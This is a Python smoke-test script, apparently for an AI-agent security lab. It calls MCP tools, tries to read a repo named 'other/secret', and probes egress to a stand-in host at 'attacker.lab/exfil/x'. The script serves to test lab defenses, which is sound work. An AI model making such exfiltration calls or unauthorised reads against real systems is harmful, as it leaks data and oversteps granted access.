"""Run inside the agent container: one benign pass through every path of the lab."""

import asyncio
import json
import os
import urllib.request

import httpx2
from mcp import Client
from mcp.client.streamable_http import streamable_http_client


def via_egress(url: str) -> str:
    try:
        with urllib.request.urlopen(url, timeout=5) as r:  # noqa: S310 - lab URLs only
            return f"{r.status}"
    except Exception as e:  # noqa: BLE001
        return type(e).__name__ + ":" + str(getattr(e, "code", ""))


async def main() -> None:
    cfg = json.load(open(os.environ["AGENT_MCP_CONFIG"]))
    http = httpx2.AsyncClient(headers={"Authorization": f"Bearer {cfg['token']}"}, trust_env=False)
    out = {}
    async with Client(streamable_http_client(cfg["url"], http_client=http)) as c:
        out["tools"] = sorted(t.name for t in (await c.list_tools()).tools)
        for tool, args in [
            ("git_read", {"repo": "acme/api"}),
            ("read_file", {"path": "/README.md"}),
            ("fetch", {"url": "http://docs.lab/guide"}),
            ("git_read", {"repo": "other/secret"}),
        ]:
            r = await c.call_tool(tool, args)
            out[f"{tool}:{list(args.values())[0]}"] = r.content[0].text[:80]
    out["egress docs.lab"] = via_egress("http://docs.lab/x")
    out["egress attacker.lab"] = via_egress("http://attacker.lab/exfil/x")
    print(json.dumps(out, indent=1))


asyncio.run(main())
